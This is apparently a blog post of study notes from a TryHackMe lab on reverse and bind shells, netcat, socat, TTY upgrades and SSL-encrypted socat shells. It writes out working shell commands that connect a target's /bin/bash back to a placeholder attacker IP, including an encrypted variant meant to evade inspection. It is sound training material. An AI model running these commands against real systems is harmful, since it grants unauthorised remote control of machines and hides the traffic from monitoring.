---
no: 11
title: "Shells Fundamentals: Reverse Shells, Bind Shells, Netcat and Socat"
summary: "Notes from TryHackMe's Shells Fundamentals room: reverse vs. bind shells, where netcat falls short, upgrading to a proper TTY, and encrypted shells with socat."
section: pentest
series: Pentest Fundamentals
part: 2
tags: [pentest, tryhackme, reverse shell, bind shell, netcat, socat]
---

Today I worked through TryHackMe's [Shells Fundamentals](https://tryhackme.com/room/shellsfundamentals) room. It covers how reverse and bind shells differ, plus netcat and socat.

## Reverse shell or bind shell?

With a **reverse shell**, we start a listener on our own machine. Then we run a payload on the target, and the payload calls back to the port we opened. The target starts the connection; we just wait for it.

A **bind shell** works the other way round. We open a port on the target machine and connect to it ourselves.

In short:

- **Reverse shell:** We open the port, the target connects to us.
- **Bind shell:** The port is opened on the target, we connect to it.

Both have the same goal: run a payload on the target and take over a shell.

## Reverse and bind shells with netcat

Netcat (`nc`) is a simple Unix tool that reads and writes data over network connections. People call it the Swiss army knife of networking.

For a **reverse shell**, we start a listener on our own machine:

```bash
nc -lvnp 4444
```

And on the target we run the payload that connects back to us:

```bash
nc <attacker-ip> 4444 -e /bin/bash
```

For a **bind shell**, the port is opened on the target instead:

```bash
# target
nc -lvnp 4444 -e /bin/bash
# attacker
nc <target-ip> 4444
```

Here `-l` means listen, `-v` verbose, `-n` skip DNS resolution, and `-p` sets the port.

The catch is that netcat doesn't encrypt anything. Everything travels in plain text, so an IDS/IPS can see the traffic and detect the attack. That's why encrypted channels are the norm in real engagements: SSL with socat, SSH tunneling, or C2 frameworks like Cobalt Strike and Metasploit's Meterpreter.

While reading the man page I did notice some SSL options, though. Sending data between two machines and comparing the plain and encrypted traffic in Wireshark would be a nice experiment.

## What is a TTY, and why "fix" the shell?

The raw shell you get from netcat isn't really a full terminal. Tab completion doesn't work, the arrow keys won't scroll through command history, pressing `Ctrl+C` kills the shell itself instead of the running command, and tools like `nano`/`vim` don't display properly. It's just awkward to use.

Upgrading that raw shell to a proper terminal (a TTY) fixes all of this. The classic route is to spawn a pty with Python first:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Then we make the shell a bit more solid:

```bash
export TERM=xterm
# background the shell with Ctrl+Z
stty raw -echo; fg
```

`TERM=xterm` makes things like arrow keys and `clear` work, while `stty raw -echo` stops our local terminal from intercepting keys so that tab completion, `Ctrl+C` and friends go straight to the remote shell.

## Which one, when?

It depends on the job:

- **Netcat:** Enough for simple tasks.
- **rlwrap + netcat:** If we want a more comfortable terminal, we can start netcat through rlwrap, which gives us command history and line editing.
- **Socat:** A more advanced tool for encrypted communication. It looks like this is what gets used most in practice.

## Shells with socat

A basic socat reverse shell looks like this. On the listener side (us):

```bash
socat -d -d TCP-LISTEN:4444 STDOUT
```

On the target:

```bash
socat TCP:<attacker-ip>:4444 EXEC:/bin/bash
```

The nice thing about socat is that it can hand us a stable TTY directly. On the listener:

```bash
socat TCP-LISTEN:4444,reuseaddr FILE:`tty`,raw,echo=0
```

On the target:

```bash
socat TCP:<attacker-ip>:4444 EXEC:"bash -li",pty,stderr,setsid,sigint,sane
```

That gives us a proper terminal without the manual pty dance above.

## Encrypted shells with socat

Now for the encrypted part. First we generate a self-signed certificate with `openssl`:

```bash
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt
```

Then we combine the key and the cert into a single `.pem` file:

```bash
cat shell.key shell.crt > shell.pem
```

On the listener side (us), we open it with that certificate:

```bash
socat OPENSSL-LISTEN:4443,cert=shell.pem,verify=0 -
```

On the target:

```bash
socat OPENSSL:<attacker-ip>:4443,verify=0 EXEC:/bin/bash
```

`verify=0` turns off certificate verification, which we need because the certificate is self-signed.

What if the target doesn't have socat installed? We serve our own socat binary and the target downloads it from us with `wget`. It doesn't even have to be saved as `socat` on the target. The quickest way to serve files is Python's built-in HTTP server:

```bash
sudo python3 -m http.server 80
```

This serves everything in the current directory on port 80. (Port 80 is privileged, so it needs `sudo`; pick a high port like 8000 and you can drop the `sudo`.)

> **Lesson learned**
> Reverse and bind shells come down to the same thing: run a payload on the target and take over a shell. The real difference is who starts the connection. Netcat is great for learning, but it sends everything in plain text and the shell it gives you is raw. In real work you need encrypted channels like socat + SSL, SSH or a C2, and a proper TTY.
